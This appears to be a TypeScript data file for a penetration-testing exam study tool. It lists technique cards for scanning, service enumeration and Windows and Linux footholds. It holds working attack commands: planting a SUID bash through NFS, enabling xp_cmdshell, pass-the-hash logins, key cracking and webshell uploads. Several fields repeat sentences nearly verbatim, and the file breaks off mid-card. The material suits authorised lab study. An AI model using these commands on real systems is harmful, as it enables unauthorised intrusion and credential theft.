import { MORE_TECHNIQUES } from "./more";
import { PRIVESC_TECHNIQUES } from "./privesc";
import { BRIEFS } from "./briefs";
import { COVER } from "./cover";
import { SERVICES_MORE } from "./services-more";
import { COMMANDS } from "./commands";
import { API_TECHNIQUES } from "./api";

export type Technique = {
  id: string;
  section: string;
  title: string;
  look: string;
  cmd: string;
  alive: string;
  dead: string;
  next: string;
};

export const SECTIONS = [
  "Exam",
  "Recon",
  "Services",
  "Web",
  "API",
  "Shells",
  "Commands",
  "Linux",
  "Windows",
  "Active Directory",
  "Passwords",
  "Tunneling",
  "Compile",
  "Report",
] as const;

const CORE: Technique[] = [
  {
    id: "exam-order",
    section: "Exam",
    title: "Order of work",
    look: "Every host starts the same way. Make a folder, then scan TCP and UDP before you look at an exploit. SNMP, TFTP, NTP, and IKE never appear on a TCP scan, so a host with no UDP pass is only half mapped. After both scans, work one open service, then the shell, then that operating system from the top. A finding is an open port with a service name, on the TCP passes or the UDP top 20. closed, filtered, and open|filtered are not findings. 161 open|filtered still gets one community-string check, then you leave it if nothing answers. Do not dig a kernel exploit from the scan.",
    cmd: `# Per host folder first. <ip> is the real address. Do not type the brackets.
mkdir -p ~/exam/<ip>/{scans,loot,shells}

# 1. Common TCP ports, with the default scripts and versions. Read this while step 2 runs.
nmap -Pn -sC -sV -oA scans/quick <ip>
# 2. Every TCP port. A service on a high port is normal here.
nmap -Pn -p- --min-rate 2000 -oA scans/alltcp <ip>
# 3. UDP. This is required on every host, not a scan you add when TCP looks empty.
# Top 20 is the exam pass. All 65535 UDP ports will take the morning.
sudo nmap -Pn -sU --top-ports 20 -T4 -oA scans/udp <ip>
# 4. Versions only on TCP ports that step 2 added.
nmap -Pn -sC -sV -p <new-ports> -oA scans/deep <ip>
# 5. One service card for each port that is actually open, TCP or UDP.
# 6. Shell, then the Linux or Windows page from the top.
# 7. Any new password gets tried on the other hosts before you leave.
grep -E '^[0-9]+/(tcp|udp) +open ' scans/*.nmap`,
    alive: "You can name the next single check, and both the TCP list and the UDP top 20 exist under scans/. That output is the finding. You can name the next single check, and both the TCP list and the UDP top 20 are under scans/. Open one service card.",
    dead: "You started from a kernel exploit, or you finished TCP and skipped UDP. Re-running the same scan is not the missing pass. That is not a finding. You started from a kernel exploit, or you finished TCP and skipped UDP. Re-running the same scan is not the missing pass. Do not dig it.",
    next: "Open Services for one open port. nmap top 20 is the UDP port pass. The Recon page runs these four scans, and the Nmap tab reads the XML. The UDP protocol scanner on that page is Cisco's tool: it sends a real DNS, NTP, TFTP, or SNMP packet and shows the reply in the terminal.",
  },
  {
    id: "exam-set",
    section: "Exam",
    title: "A set, not one host",
    look: "A challenge set is several hosts and often two networks. These are the checks, in order. Each line is a method. Mark it dead and move on. It is not a walkthrough of one lab. A finding is one proved step: a second site, a real LFI file, a file from anonymous FTP, sudo -l, a mailbox you could read, or a password that logs into the next host. A CMS you already shelled, or DCSync denied from the first web user, is noise. Do not stay there.",
    cmd: `# 1. Every host: TCP and UDP. A second web port is a second site.
# 2. Web: name the product. Then that product's default login. Then upload, or the bug that needs the login.
#    The IP shows the IIS default page: add the FQDN from the certificate or a note, and request that name.
# 3. LFI: prove it with a real file, then the same parameter for a user's SSH key. The SSH port may not be 22.
# 4. FTP: anonymous, then read the files. A note that names a user is the next login.
# 5. On a Linux shell: sudo -l, then sudo -V (Baron), then the kernel card. Not the kernel first.
# 6. On a Windows shell: history, then transcripts, then a .kdbx, then whoami /groups.
# 7. A password you already have, and port 110 or 143 is open: read that mailbox. Do not send mail.
# 8. That same password, once: SMB, WinRM, RDP, SSH, on the other hosts you can already reach.
# 9. A second subnet on the shell: the tunnel card, then this list again on the new hosts.
# 10. Domain admin or replication rights: DCSync. Not from the first web user.`,
    alive: "You can name the external host, the password that moved you, and the network you still cannot scan from Kali. That output is the finding. You can name the external host, the password that moved you, and the network you still cannot scan from Kali. Stay on that gap.",
    dead: "You are still on the first CMS after it gave you a shell, or DCSync from that web user returned access denied. That is not a finding. You are still on the first CMS after it gave you a shell, or DCSync from that web user returned access denied. Move on. Do not retry DCSync.",
    next: "The password card, then the tunnel card if a second NIC exists. The AD page starts when whoami shows a domain.",
  },
  {
    id: "exam-stuck",
    section: "Exam",
    title: "When you are stuck",
    look: "A dead vector feels like activity. A live one has a precondition you can prove. A finding is a new fact: a credential, a writable path, an unquoted service, SeImpersonate, or NOPASSWD. Feeling busy is noise. The same nmap, the same gobuster list, and a 441-byte file are not findings. Do not rerun them.",
    cmd: `# Ask, in order:
# 1. Did I finish service enum on every open port?
# 2. Did I try every password I already have, on every host?
# 3. Did I check localhost-only ports and a second NIC?
# 4. Did I read history, configs, and shares, not just PEAS red text?
# 5. Only then: version bugs (sudo, kernel) as last resort.`,
    alive: "A new credential, a writable path, an unquoted service, SeImpersonate, or NOPASSWD sudo. That output is the finding. A new credential, a writable path, an unquoted service, SeImpersonate, or NOPASSWD. Stay on that one.",
    dead: "Re-running the same nmap, the same gobuster wordlist, or a 441-byte 'exe' that is not a real binary. That is not a finding. You are re-running the same nmap, the same wordlist, or executing a few-hundred-byte file. Write the failed check and move to the next card.",
    next: "Write the failed check in one line so you do not repeat it. Move to the next card in the same section.",
  },
  {
    id: "exam-proof",
    section: "Exam",
    title: "Proof screenshots",
    look: "The screenshot must show the flag, the target IP, and your privilege in one frame. A cropped flag, or three separate commands, fails review. A finding is one frame that shows the flag, the target IP, and whoami or id, with the prompt still in the shot. Flag text copied into notes, or a crop that hides the prompt, is not a finding. Do not pivot until the image is in the host folder.",
    cmd: `# One command, one screenshot. Do not crop.
# hostname -I is a single line, so the flag stays on screen. ip a is too tall.
# Linux, low user
id; hostname; hostname -I; cat /home/<user>/local.txt
# Linux, root
id; hostname; hostname -I; cat /root/proof.txt

# Windows. & continues even if one command fails.
whoami & hostname & ipconfig & type C:\\Users\\<user>\\Desktop\\local.txt
whoami & hostname & ipconfig & type C:\\Users\\Administrator\\Desktop\\proof.txt
ls -la /home/<user>/local.txt /root/proof.txt`,
    alive: "whoami is the low user for local.txt, and root or nt authority\\system (or a local admin) for proof.txt, with the IP visible. That output is the finding. whoami is the low user for local.txt, and root or nt authority\\system or a local admin for proof.txt, with the IP visible. Screenshot that line.",
    dead: "Flag text copied into notes with no screenshot, or a screenshot that hides the prompt. That is not a finding. The flag is only in your notes, or the screenshot hides the prompt. Do not move on until one frame has all three.",
    next: "Save the image in that host's folder before you pivot away.",
  },
  {
    id: "recon-nmap",
    section: "Recon",
    title: "Nmap",
    look: "Four passes, then you stop scanning. The first names the common TCP services. The second finds TCP ports outside that list. The third is UDP, which a TCP scan cannot see. The fourth asks for versions only on the new TCP ports. Ignore closed ports. A finding is an open port with a version or a service name. closed and filtered are not findings. open|filtered on UDP means no answer, except 161, which still gets one community string. Do not spend forty minutes on RPC alone, and do not scan all UDP ports.",
    cmd: `nmap -Pn -sC -sV -oA scans/quick <ip>
nmap -Pn -p- --min-rate 2000 -oA scans/alltcp <ip>
sudo nmap -Pn -sU --top-ports 20 -T4 -oA scans/udp <ip>
nmap -Pn -sC -sV -p <open> -oA scans/deep <ip>
grep -E '^[0-9]+/(tcp|udp) +open ' scans/*.nmap`,
    alive: `PORT     STATE SERVICE VERSION
8000/tcp open  http    Apache httpd 2.4.54 ((Win64) PHP/7.4.30)
445/tcp  open  microsoft-ds
2222/tcp open  ssh     OpenSSH
# That output is the finding. An open line with a version, such as 8000/tcp http or 445/tcp microsoft-ds. Open that service card. Ignore the closed lines.`,
    dead: "All filtered, or only 135/139 with no 445 and no web. Do not spend 40 minutes on RPC alone. That is not a finding. All filtered, or only 135/139 with no 445 and no web. Do not dig RPC. Finish the UDP top 20 if it is missing, then leave the host or take the next open port.",
    next: "One service at a time, highest value first: web, SMB, FTP, SSH, WinRM, MSSQL. The same four scans can be started from the Recon page, and searchsploit is there for the version string.",
  },
  {
    id: "recon-search",
    section: "Recon",
    title: "Version to exploit",
    look: "A version only matters if searchsploit or a CMS admin panel gives a public issue you can reach. 'Apache 2.4' by itself is not a foothold. A finding is a searchsploit title for the exact product and version, with a precondition you can already reach. Apache 2.4 by itself is noise. A kernel CVE on a fully patched box, or an exploit that needs a module you cannot touch, is noise. Do not compile it.",
    cmd: `searchsploit <name> <version>
searchsploit -x <id> | head
searchsploit -t <name>
searchsploit -x <id> | head`,
    alive: "A matching title for the exact product (RiteCMS upload, sudo 1.8.31, a CMS you can log into). That output is the finding. A title for the exact product, such as a CMS upload or that sudo build. Confirm the precondition before you compile.",
    dead: "A kernel CVE for a fully patched 2022 box with dozens of hotfixes, or an exploit that needs a module you cannot reach. That is not a finding. The title is a kernel CVE for a patched box, or it needs a module you cannot reach. Do not dig it. Leave the version.",
    next: "Confirm the precondition (login, writable path, old sudo) before you compile anything.",
  },
  {
    id: "svc-map",
    section: "Services",
    title: "Port decision",
    look: "Each port has one first check. If that check is empty, leave the port. The card for that service has how to talk to it and what an actual win looks like. A finding is a share, an anonymous login, a directory, or a banner that names a product. A port that accepts TCP and then gives you nothing to read is noise. The port number alone is not a finding. Do not invent a client for it.",
    cmd: `# 21 FTP          anonymous, then files. Write only if it is a web root.
# 22 SSH          banner, then a key or a password you already have
# 25/465/587 SMTP VRFY names. Not a shell.
# 53 DNS          zone transfer, then the certificate name
# 69/udp TFTP     one filename from the enum script
# 80 HTTP         title and one directory list
# 110/995 POP     a mailbox you already have a password for
# 111/2049 NFS    showmount, then squash
# 123/udp NTP     does it answer. monlist is a host list, not a shell.
# 137/139 NetBIOS name and workgroup, then SMB
# 143/993 IMAP    same as POP
# 389/636 LDAP    anonymous base, then descriptions
# 443 HTTPS       certificate name, then the same web cards
# 445 SMB         null, then guest, then the password you have
# 512-514 rlogin  only with a user or a .rhosts you already found
# 5900 VNC        no auth, or a password you already have
# 5985 WinRM      nxc, then evil-winrm
# 1433/3306/5432/1521  SQL. The SQL card picks the client.
# 3389 RDP        nxc rdp, then the GUI
# 500/udp IKE    ike-scan. A transform is not a password.
# 623/udp IPMI   one default, then the hash on SSH
# 5060 SIP       methods and extensions. An extension is a username.
# 5353/udp mDNS  the hostname only. Do not answer for it.
# 548 AFP        guest volumes, then read them like a share
# 631 CUPS       the printer page. 401 means a normal login.
# 1099 RMI       the bound name. Unknown class, stop.
# 2049 NFS       already above. 3128 is a proxy, not a shell.
# 3690 SVN       list the repo. Read it. Do not commit.
# 6000 X11       only if access is granted
# 8009 AJP       Tomcat's backend. Check the HTTP port beside it.
# 9200 Elastic   indices, then one search
# 11211 Memcached stats, then one key. Do not flush.
# 2375 Docker    /version with no login is root on that host
# 27017 Mongo    list databases only if it did not ask for a password
# high port       the same service as the low one`,
    alive: "A share, an anonymous login, a directory, or a banner that names a product. That output is the finding. A share, an anonymous login, a directory, or a product name. Open that service card and stay there.",
    dead: "A port that accepts TCP and then gives you nothing to read. Move on. That is not a finding. The port accepts a connection and returns nothing you can read. Tick it and move on. Do not write a custom client.",
    next: "Open the card for that service.",
  },
  {
    id: "svc-ftp",
    section: "Services",
    title: "FTP",
    look: "Anonymous login, or a password you already found. First you list. Then you read. You upload only when the directory is something the host will execute. A finding is 230 Login successful and a file you can get, or a directory you can write that the host will execute. 530 Login incorrect, when you have no other password, is noise. A banner that is not exactly vsftpd 2.3.4 is not that backdoor. Do not hydra rockyou in the first hour.",
    cmd: `# FIRST
ftp <ip>
# Name: anonymous   Password: (empty, or anonymous)
ls -la
get <file>
bye
# TALK, non-interactive
wget -m ftp://anonymous:anonymous@<ip>/
nxc ftp <ip> -u anonymous -p ''
# USE IT
# a pdf, txt, config, or key: read it, take the password, try it on SSH and the web login
# a directory you can put into, and the web root or a cron job is that directory:
# put a webshell or a script. Confirm it is requested. Then stop uploading.
# banner exactly vsftpd 2.3.4: one backdoor PoC you have practised. Any other banner is not that bug.
curl -s ftp://anonymous:anonymous@<ip>/ --list-only`,
    alive: `230 Login successful.
-r--r--r-- 1 ftp ftp  umbraco.pdf
# That output is the finding. 230 Login successful and a filename such as a pdf or a key. Download it and read it. Stay on that file.`,
    dead: "530 Login incorrect and you have no other creds. Do not hydra the whole rockyou list in the first hour. That is not a finding. 530 Login incorrect and you have no other creds. Do not hydra rockyou. Move to the next port.",
    next: "Read every downloaded file for users, passwords, and hostnames. Add those names to /etc/hosts if the site wants an FQDN.",
  },
  {
    id: "svc-ssh",
    section: "Services",
    title: "SSH and private keys",
    look: "First the banner, so you know it is SSH. Then a key or a password you already found. You cannot read a passphrase out of the key file. A version string is not an exploit unless it is one you have already practised for that exact build. A finding is a key that asks for a passphrase and then cracks, or a login that gives a shell. Permission denied (publickey) for the wrong user is noise. The banner version is not an exploit unless you have already practised that exact build. Do not hydra SSH.",
    cmd: `# FIRST
nc -nv <ip> 22
# TALK
ssh <user>@<ip>
chmod 600 id_key
ssh -i id_key <user>@<ip>
ssh-keygen -y -f id_key
# a prompt here means the key is protected
ssh2john id_key > key.hash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
# USE IT
# a shell: id, then sudo -l, then the Linux page
# you will need a tunnel later: SSH -L, -D, or -R. Do that before you upload Chisel.
ssh-keygen -l -f id_key`,
    alive: `Enter passphrase for key 'id_key':
# after john:
id_key:fireball
# then a shell as that user
# That output is the finding. A passphrase prompt, then john prints the password, then a shell as that user. Stay on the Linux page. sudo -l before any kernel.`,
    dead: "Permission denied (publickey) with the wrong user, or 'no password hashes loaded' because the file is not a key. That is not a finding. Permission denied (publickey) with the wrong user, or no password hashes loaded because the file is not a key. Do not brute the passphrase by hand, and do not hydra the port.",
    next: "Once in: id, sudo -l, then the Linux page. Do not start with kernel.",
  },
  {
    id: "svc-smb",
    section: "Services",
    title: "SMB shares",
    look: "First null, then guest, then a password you already have. READ means download. WRITE means upload only if something on the host will run that file. (Pwn3d!) means admin, and that is a shell. No relay, no poison, no coerce. A finding is a share marked READ or WRITE, or (Pwn3d!). NT_STATUS_ACCESS_DENIED on every share, including null, is noise. Relay, poison, and coerce are not this exam path. Do not dig them. MS17-010 is only a finding when the script prints VULNERABLE.",
    cmd: `# FIRST
nxc smb <ip> -u '' -p ''
nxc smb <ip> -u guest -p ''
smbclient -N -L //<ip>/
# TALK
smbclient //<ip>/<share> -N
# ls, get file, put file
smbmap -H <ip> -u <user> -p '<pass>' -d <DOMAIN>
smbclient //<ip>/<share> -U '<DOMAIN>/<user>%<pass>' -c 'prompt OFF; recurse ON; mget *'
# USE IT
# READ: grep the download for password, user, key
# WRITE into a web root: upload one shell, request it once
# nxc says (Pwn3d!): you are admin
nxc smb <ip> -u <user> -p '<pass>' -x whoami
# a hash you already have, before you crack it
nxc smb <ip> -u <user> -H <nt>
# MS17-010 only if the script says VULNERABLE. One PoC. Then stop.
nmap -Pn -p445 --script smb-vuln-ms17-010 <ip>
nxc smb <ip> -u <user> -p '<pass>' --shares`,
    alive: `transfer   READ, WRITE
Users      READ ONLY
ADMIN$     NO ACCESS
# That output is the finding. A share with READ or WRITE, or (Pwn3d!). Download what you can read. One webshell only if the share is a web root.`,
    dead: "NT_STATUS_ACCESS_DENIED on every share, including null. Stop. Come back when you have a password. That is not a finding. ACCESS_DENIED on null, guest, and every share. Stop. Come back when you have a password. Do not relay.",
    next: "grep the download for password, user, key, flag. Upload only to a share marked WRITE.",
  },
  {
    id: "svc-http",
    section: "Services",
    title: "HTTP first pass",
    look: "Title, server header, a vhost, a CMS path. 80 and 8080 and 8000 are this card. 443 is the HTTPS card first, because the certificate name changes the host. A finding is a path, a product name, or a vhost whose title is not the default page. Only / and an IIS or Apache default page, after one wordlist, is noise. A missing header is not a finding. Do not start a third wordlist before you have checked 8000 and 8080.",
    cmd: `# FIRST
curl -sI http://<ip>/
whatweb http://<ip>
# TALK
gobuster dir -u http://<ip>/ -w /usr/share/wordlists/dirb/common.txt -q
# a name the site demands
echo '<ip> web.exam.local' | sudo tee -a /etc/hosts
curl -sI http://web.exam.local/
# USE IT
# a product name: the Web section, default creds for that product, then one bug class
# a login: the password you already found, once, in the browser
# not a TLS problem and not a missing header
curl -s http://<ip>/ | head -n 30`,
    alive: `/cms (Status: 301)
/cms/admin.php
Title: something other than 'IIS Windows Server'
# That output is the finding. A path such as /cms or a title that is not the default page. Name the product and try that product's default login once.`,
    dead: "Only / and a default page, and the bigger wordlist also returns nothing. Check other ports (8000, 8080) before a third wordlist. That is not a finding. Only / and a default page, and the bigger wordlist is also empty. Check 8000 and 8080, then leave HTTP. Do not run a third list.",
    next: "Identify the product, then try default creds for that product before you hunt CVEs.",
  },
  {
    id: "svc-smtp",
    section: "Services",
    title: "SMTP",
    look: "25, 465, 587. First the banner and whether VRFY is allowed. Mail gives you usernames. An open relay is a note, not a shell. The mail client linked from this card is the same conversation for SMTP, POP3, and IMAP. A finding is 250 User exists for a name you can save, or a password sitting in a banner you already received. An open relay is a note, not a shell. Connection refused on VRFY, with no webmail, is noise. Do not send mail and do not hydra SMTP.",
    cmd: `# mail client linked from this card: one command, then the raw reply
# SMTP, POP3, and IMAP. Plain, STARTTLS or STLS, and implicit TLS.
# FIRST
nc -nv <ip> 25
# banner, then type
# EHLO exam
# VRFY root
# EXPN root
# TALK
nmap -Pn -p 25,465,587 --script smtp-commands,smtp-enum-users <ip>
# one relay check. 250 to a recipient you did not authenticate for means it relays.
# MAIL FROM:<a@a.com>
# RCPT TO:<b@b.com>
# USE IT
# names go to the user list for SMB, WinRM, and the web login
# a password inside a bounce or a banner is tried once, by hand
# you do not send mail and you do not hydra SMTP`,
    alive: "250 User exists for names you can add to a spray list. That output is the finding. 250 for a real name. Add it to the user list for SMB, WinRM, and the web login. Stay on those, not on SMTP.",
    dead: "Connection refused to VRFY and no webmail. Do not camp here. That is not a finding. VRFY is refused and there is no webmail. Do not camp here and do not hydra port 25.",
    next: "Take the names to SMB, WinRM, or the web login. POP3 and IMAP are the same mail client, once you already have a password.",
  },
  {
    id: "svc-dns",
    section: "Services",
    title: "DNS",
    look: "53. First a zone transfer. If the app wants a hostname, the certificate or the error page tells you the name. DNS is a map, not a shell. A finding is a zone full of hostnames, a TXT record that holds a password, or a hosts-file name that changes the site. Transfer refused, when the site already works by IP, is noise. DNSAdmins is not this card. Do not scan the whole domain from one lab host.",
    cmd: `# FIRST
dig axfr @<ip> <domain>
dig @<ip> <domain> NS
dig @<ip> <domain> TXT
# TALK
host -l <domain> <ip>
dnsrecon -d <domain> -n <ip> -t axfr
# the site breaks until the name resolves
echo '<ip> web.exam.local' | sudo tee -a /etc/hosts
curl -sI http://web.exam.local/
# USE IT
# every new hostname in the exam range gets the HTTP card
# a TXT record with a password is tried on SSH and the web login
# DNSAdmins is the AD card, and only if whoami /groups already showed it
dig axfr @<ip> <domain> +noall +answer`,
    alive: "A list of hostnames, or the site changes after you set the hosts entry. That output is the finding. A hostname list, or the page changes after the hosts entry. Enumerate those names. A password in TXT is tried once.",
    dead: "Transfer refused and the site works by IP. Skip. That is not a finding. Transfer refused and the site works by IP. Skip. Do not brute subdomains.",
    next: "Enumerate the new names. Do not scan the whole domain if you are on a single lab host.",
  },
  {
    id: "svc-snmp",
    section: "Services",
    title: "SNMP",
    look: "Community string public or private, then users and processes inside the walk. A finding is a community string that answers, then a user, a process, or a command line that contains a password. Timeout on public and private is noise. sysDescr by itself, with no account and no command line, is not a shell. Do not walk random OIDs for an hour.",
    cmd: `onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <ip>
snmpwalk -v2c -c public <ip>
snmpwalk -v2c -c public <ip> 1.3.6.1.2.1.25.4.2.1.2
snmpwalk -v2c -c public <ip> 1.3.6.1.4.1.77.1.2.25`,
    alive: "sysDescr plus a user or a command line with a password. That output is the finding. sysDescr plus a username or a process command that contains a password. Reuse that string. Stay on the password, not on SNMP.",
    dead: "Timeout on public and private. Leave it. That is not a finding. Timeout on public and private. Leave it. Do not brute community strings beyond the short list.",
    next: "Reuse any string you find. SNMP rarely gives a shell by itself.",
  },
  {
    id: "svc-ldap",
    section: "Services",
    title: "LDAP",
    look: "389 or 636. First an anonymous base search, so you learn the DC= suffix. Then users and description. A password in description is the win. LDAPS is the same search with a different URL. A finding is a naming context and a user, or a password sitting in description or info. Operations error or strong auth required, when you have no creds, is noise. A user list is not a spray. Do not spray it from this card.",
    cmd: `# FIRST
ldapsearch -x -H ldap://<ip> -s base namingcontexts
# TALK. Use the suffix it just printed.
ldapsearch -x -H ldap://<ip> -b 'DC=exam,DC=local' '(objectClass=person)' sAMAccountName description info
# creds you already have
ldapsearch -x -H ldap://<ip> -D '<user>@exam.local' -w '<pass>' -b 'DC=exam,DC=local' '(objectClass=user)' sAMAccountName description
# 636
ldapsearch -x -H ldaps://<ip> -s base namingcontexts
# dump, once the bind works
ldapdomaindump -u '<domain>\\<user>' -p '<pass>' ldap://<ip> -o loot/ldap
# USE IT
# a password in description or info: try it on SMB and WinRM
# a user list: save it. Do not spray it yet.`,
    alive: "A naming context and user entries. Bonus: description contains a password. That output is the finding. A naming context, user names, and especially a password in description. Try that password once on SMB and WinRM.",
    dead: "Operations error / strong auth required and you have no creds. That is not a finding. Strong auth required and you have no password. Stop. Do not guess binds.",
    next: "Spray what you found. If this is a DC, move to the AD section.",
  },
  {
    id: "svc-nfs",
    section: "Services",
    title: "NFS",
    look: "111 and 2049. First showmount. Then mount and read ls -la. root_squash means you become nobody. no_root_squash means files you create as root on Kali stay root on the server. A file owned by uid 1000 is yours if you become uid 1000. A finding is an export you can mount, a uid you can become, or no_root_squash so a SUID bash stays root on the server. An empty export list is noise. root_squash with every file owned by root is noise. Do not keep looking for a squash bypass.",
    cmd: `# FIRST
showmount -e <ip>
# TALK
mkdir -p /mnt/nfs
sudo mount -t nfs <ip>:/share /mnt/nfs -o nolock
ls -la /mnt/nfs
# USE IT. uid impersonation when the file is owned by 1000 and squash is on
sudo useradd -u 1000 nfsuser 2>/dev/null
sudo -u nfsuser cp /mnt/nfs/id_rsa ~/loot/
# no_root_squash
sudo cp /bin/bash /mnt/nfs/rootbash
sudo chmod 4755 /mnt/nfs/rootbash
# on the server
/share/rootbash -p
id
# later, on the server, the proof of the option
cat /etc/exports
cat /etc/exports`,
    alive: `/home * (rw,no_root_squash)
# files owned by a uid you can impersonate
# That output is the finding. no_root_squash, or files owned by a uid you can impersonate. Copy the key or plant the SUID bash. Stay on that file.`,
    dead: "Export list empty, or mount works but every file is root-only and squash is on. That is not a finding. The export list is empty, or the mount works but every file is root-only and squash is on. Read nothing more. Move on.",
    next: "Copy keys or, if no_root_squash, plant a SUID bash from a root-mapped mount.",
  },
  {
    id: "svc-sql",
    section: "Services",
    title: "A SQL port is open",
    look: "You are on Kali. The port number picks the client. Do not open mysql against 1433. The banner confirms the engine. One login you already have a reason to try. No wordlist. A finding is a banner that names MySQL, MariaDB, Microsoft SQL, PostgreSQL, or Oracle, so you know the next card. A port that accepts TCP and a version scan that says unknown is noise. Do not guess clients, and do not open mysql against 1433.",
    cmd: `# FIRST
nc -nv <ip> <port>
nmap -Pn -sV -p <port> <ip>
# 3306   mysql -h <ip> -P 3306 -u root -p
# 1433   nxc mssql, then impacket-mssqlclient
# 5432   psql -h <ip> -p 5432 -U postgres -d postgres
# 1521   sqlplus, and only if which sqlplus prints a path
# 1434/udp names the instance. It is not a login.
nmap -Pn -sU -p 1434 --script ms-sql-info <ip>
which sqlplus`,
    alive: "The banner names MySQL, MariaDB, Microsoft SQL, PostgreSQL, or Oracle, and you know which card is next. That output is the finding. The banner names the engine. Open that engine's card. One default login, then passwords you already have.",
    dead: "The port accepts TCP and the version scan says unknown. One nc. Then leave it. Do not guess clients. That is not a finding. The port accepts TCP and the version is unknown. One nc, then leave it. Do not try every database client.",
    next: "The engine card. A password from a web config is tried once. An empty sa or empty root is the one default.",
  },
  {
    id: "svc-mysql",
    section: "Services",
    title: "MySQL",
    look: "3306 from Kali. root with an empty password, or the user and password already sitting in a config. Every statement inside the client ends with a semicolon. A hash you can reuse beats a file-write. A finding is a welcome banner and a database, or a password or hash in a table. Access denied, when the web app did not give you a password, is noise. file_priv and LOAD_FILE are a file read, not a shell. Do not hydra 3306 and do not jump to a UDF.",
    cmd: `# FIRST
nc -nv <ip> 3306
mysql -h <ip> -P 3306 -u root -p
# Enter for an empty password. A space after -p is not the password.
# a password you already found, no space after -p
mysql -h <ip> -P 3306 -u <user> -p'<pass>'
# INSIDE
SHOW DATABASES;
USE <db>;
SHOW TABLES;
SELECT * FROM users LIMIT 20;
SELECT user,file_priv FROM mysql.user;
# USE IT
# FILE priv is Y. This reads a file. It does not give you a shell.
SELECT LOAD_FILE('/etc/passwd');
# INTO OUTFILE only if you already know a web root this account can write
# a UDF is not the next step
mysql -h <ip> -P 3306 -u root -e 'SHOW DATABASES;'`,
    alive: "Welcome to the MariaDB or MySQL monitor, then a list of databases. A password or a hash in a table. That output is the finding. The monitor welcome, then a database or a hash. Take the hash to the identify builder. Stay on that secret.",
    dead: "Access denied, and the web app did not give you a password. Do not hydra 3306. That is not a finding. Access denied, and you have no password from the app. Do not hydra 3306.",
    next: "The hash goes to the identify builder. Reuse a clear password on SSH and the web login before you think about writing a file.",
  },
  {
    id: "svc-mssql",
    section: "Services",
    title: "MSSQL",
    look: "1433 from Kali. nxc checks the login. impacket-mssqlclient is the shell. SQL auth and Windows auth are different commands. xp_cmdshell is only enabled after the server already says you are sysadmin. A finding is xp_cmdshell printing a Windows user, IS_SRVROLEMEMBER returning 1, or EXECUTE AS LOGIN = sa working. Login failed for sa and for the password you already hold is noise. This port is not EternalBlue. Do not dig a second impersonation query after the first is empty.",
    cmd: `# FIRST
nmap -Pn -sV -p 1433 <ip>
nxc mssql <ip> -u sa -p ''
nxc mssql <ip> -u sa -p '<pass>'
nxc mssql <ip> -u '<domain>\\<user>' -p '<pass>'
# TALK. SQL login
impacket-mssqlclient sa:'<pass>'@<ip>
# Windows login
impacket-mssqlclient '<domain>/<user>:<pass>'@<ip> -windows-auth
# INSIDE
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');
EXEC xp_cmdshell 'whoami';
# 1 from the role check, and xp_cmdshell says it is off
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
# role check was 0. One impersonation query, then stop.
SELECT distinct b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'sa';`,
    alive: "xp_cmdshell prints a Windows user, or IS_SRVROLEMEMBER returns 1, or EXECUTE AS LOGIN = 'sa' works. That output is the finding. xp_cmdshell prints a user, or the role check is 1, or you became sa. whoami from that shell is the service account. SeImpersonate there is a Potato, not another SQL statement.",
    dead: "Login failed for sa and for the password you already hold. This port is not EternalBlue. Leave it. That is not a finding. Login failed for sa and for the password you hold. Leave the port. Do not treat it as EternalBlue.",
    next: "whoami from xp_cmdshell is the service account. SeImpersonate on that token is a Potato. It is not another SQL statement.",
  },
  {
    id: "svc-rdp",
    section: "Services",
    title: "RDP",
    look: "3389. First confirm the password with nxc. Then open the desktop. RDP is a login, not an exploit. A hash is only for /pth after nxc already says that hash is an admin. A finding is a desktop for a user nxc already accepted. Account restrictions or logon type denied is noise for RDP, and the same password can still be a finding on WinRM or SMB. Do not hydra RDP. A hash is only for /pth after nxc smb -H already showed admin.",
    cmd: `# FIRST
nxc rdp <ip> -u <user> -p '<pass>'
# TALK
xfreerdp /v:<ip> /u:<user> /p:'<pass>' /cert:ignore /dynamic-resolution +clipboard /drive:loot,/tmp/loot
# hash, only after nxc smb with -H already showed admin
xfreerdp /v:<ip> /u:<user> /pth:<nt> /cert:ignore
# USE IT
# proof.txt on the desktop, a password in a file, a mapped drive so you can copy it out
# logon type denied: the password can still be WinRM or SMB. Do not hydra RDP.`,
    alive: "A desktop. whoami shows the user you expected. That output is the finding. A desktop, and whoami is the user you expected. Read proof.txt or a password file, then leave the GUI.",
    dead: "Account restrictions or logon type denied. The password can still work for WinRM or SMB. That is not a finding. Logon type denied. Do not hydra 3389. Try the same password on WinRM or SMB.",
    next: "Prefer WinRM or a shell for exam speed. Use RDP when you need a GUI (BloodHound collection is usually not that).",
  },
  {
    id: "svc-winrm",
    section: "Services",
    title: "WinRM",
    look: "5985, or 5986 for HTTPS. First nxc. Then evil-winrm. This is a shell you already earned with a password or a hash. It is not an exploit. A finding is an Evil-WinRM prompt. WinRM is not available, or the user is not in Remote Management Users, is noise for this port. The same password on SMB can still be a finding. Do not treat a failed WinRM login as a dead password.",
    cmd: `# FIRST
nxc winrm <ip> -u <user> -p '<pass>'
nxc winrm <ip> -u <user> -H <nt>
# TALK
evil-winrm -i <ip> -u <user> -p '<pass>'
evil-winrm -i <ip> -u <user> -H <nt>
# inside the shell
upload /tmp/agent.exe C:\\Users\\Public\\agent.exe
download C:\\Users\\<user>\\Desktop\\proof.txt /tmp/proof.txt
# USE IT
whoami /all
# then the Windows page, top to bottom
# not in Remote Management Users: the same password on SMB is still worth a share listing`,
    alive: `Evil-WinRM shell
*Evil-WinRM* PS C:\\Users\\<user>>
# That output is the finding. The Evil-WinRM prompt. whoami /all, then the Windows page from the top. Do not keep scanning.`,
    dead: "WinRM is not available or the user is not in Remote Management Users. Try SMB with the same password. That is not a finding. WinRM is closed to this user. Try SMB with the same password. Do not hunt a WinRM exploit.",
    next: "whoami /all immediately. Then the Windows page.",
  },
  {
    id: "web-id",
    section: "Web",
    title: "Identify the app",
    look: "Product name and version in the page, footer, /admin, readme, or a generator meta tag. Default creds are product-specific. A finding is a named product, and a login that accepts that product's default pair. A custom page with no version and no login is noise. Do not searchsploit the word Apache.",
    cmd: `curl -s http://<ip>:<port>/ | head
# common first logins to try only after you know the product
# admin / admin
